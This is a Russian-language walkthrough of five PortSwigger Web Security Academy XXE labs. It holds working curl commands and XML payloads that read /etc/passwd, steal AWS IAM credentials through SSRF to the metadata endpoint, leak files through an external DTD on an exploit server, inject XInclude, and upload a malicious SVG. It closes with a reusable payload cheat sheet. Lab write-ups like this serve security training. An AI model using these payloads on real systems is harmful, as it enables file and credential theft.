# XXE Injection — все техники (5 лабов)

**Platform:** PortSwigger WSA | **Category:** Web / XXE | **Difficulty:** Apprentice–Practitioner | **Date:** 2026-05-17 | **Status:** ✅

> Пропущены: blind out-of-band лабы (требуют Burp Collaborator)

---

## Суть

XXE (XML External Entity) — когда XML-парсер обрабатывает внешние сущности, можно читать файлы с сервера, делать SSRF или эксфильтровать данные через error messages.

**Точки входа:** `POST /product/stock` с `Content-Type: application/xml`, параметры форм, загрузка файлов (SVG).

---

## Лабы и техники

| Лаб | Техника | Пейлоад |
|-----|---------|---------|
| Retrieve files | Прямой XXE | `<!ENTITY xxe SYSTEM "file:///etc/passwd">` |
| SSRF | XXE → внутренний URL | `<!ENTITY xxe SYSTEM "http://169.254.169.254/...">` |
| Blind error messages | Внешний DTD + error path | DTD на exploit server |
| XInclude | Без корневого XML-контроля | `<xi:include parse="text" href="file:///etc/passwd"/>` |
| Via file upload | SVG с XXE | SVG → PNG через Batik, текст читается через OCR |

---

## Эксплуатация

### 1. Retrieve files — прямой XXE
```bash
curl -s https://<lab>/product/stock -X POST \
  -H "Content-Type: application/xml" \
  -d '<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<stockCheck><productId>&xxe;</productId><storeId>1</storeId></stockCheck>'
```

### 2. XXE → SSRF (AWS metadata)
```bash
curl -s https://0abd00e70445c9cd8069f8f4004100a2.web-security-academy.net/product/stock -X POST \
  -H "Content-Type: application/xml" \
  -d '<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/admin">]>
<stockCheck><productId>&xxe;</productId><storeId>1</storeId></stockCheck>'
# Ответ: AWS Access Key, SecretAccessKey, Token
```

### 3. Blind XXE через error messages (внешний DTD)
```bash
# Шаг 1: загружаем DTD на exploit server (/exploit)
# Content-Type: text/xml
DTD='<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; error SYSTEM '"'"'file:///nonexistent/%file;'"'"'>">
%eval;
%error;'

# Шаг 2: XXE с ссылкой на DTD
curl -s https://<lab>/product/stock -X POST \
  -H "Content-Type: application/xml" \
  -d '<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "https://<exploit-server>/exploit"> %xxe;]>
<stockCheck><productId>1</productId><storeId>1</storeId></stockCheck>'
# Ответ содержит /etc/passwd в error message
```

### 4. XInclude attack (нет контроля над root XML)
```bash
# Параметр productId встраивается в XML без нашего контроля
curl -s https://<lab>/product/stock -X POST \
  -d 'productId=<foo+xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include+parse="text"+href="file:///etc/passwd"/></foo>&storeId=1'
```

### 5. XXE via SVG file upload
```bash
# Создаём SVG с XXE
cat > shell.svg << 'EOF'
<?xml version="1.0" standalone="yes"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/hostname">]>
<svg xmlns="http://www.w3.org/2000/svg" width="500" height="100">
<text font-size="40" x="10" y="60" fill="black">&xxe;</text>
</svg>
EOF

# Загружаем как аватар комментария
curl -b c.txt -X POST https://<lab>/post/comment \
  -F "avatar=@shell.svg;type=image/svg+xml" \
  -F "csrf=$CSRF" -F "postId=1" -F "comment=x" -F "name=x" -F "email=x@x.com"

# Скачиваем сгенерированный PNG и читаем OCR
curl https://<lab>/post/comment/avatars?filename=<N>.png > out.png
tesseract out.png stdout
# Submit: POST /submitSolution answer=<hostname>
```

---

## Вывод

- Всегда пробовать `/product/stock` с XML — стандартная точка XXE в лабах
- Blind XXE: error message path позволяет получить содержимое файла в сообщении об ошибке
- XInclude: работает если контролируем только значение параметра, не весь XML
- SVG upload: Batik рендерит XXE → читать PNG через tesseract
- SSRF через XXE: `http://169.254.169.254/` → AWS metadata, `http://169.254.169.254/latest/meta-data/iam/security-credentials/admin`

---

## Пейлоады на будущее

```xml
<!-- Прямой файл -->
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<tag>&xxe;</tag>

<!-- SSRF -->
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]>
<tag>&xxe;</tag>

<!-- Blind error exfil (DTD на exploit server) -->
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file:///x/%file;'>">
%eval; %error;

<!-- XInclude -->
<xi:include xmlns:xi="http://www.w3.org/2001/XInclude" parse="text" href="file:///etc/passwd"/>

<!-- SVG -->
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/hostname">]>
<svg><text>&xxe;</text></svg>
```

---

## References
- https://portswigger.net/web-security/xxe
- https://portswigger.net/web-security/xxe/blind
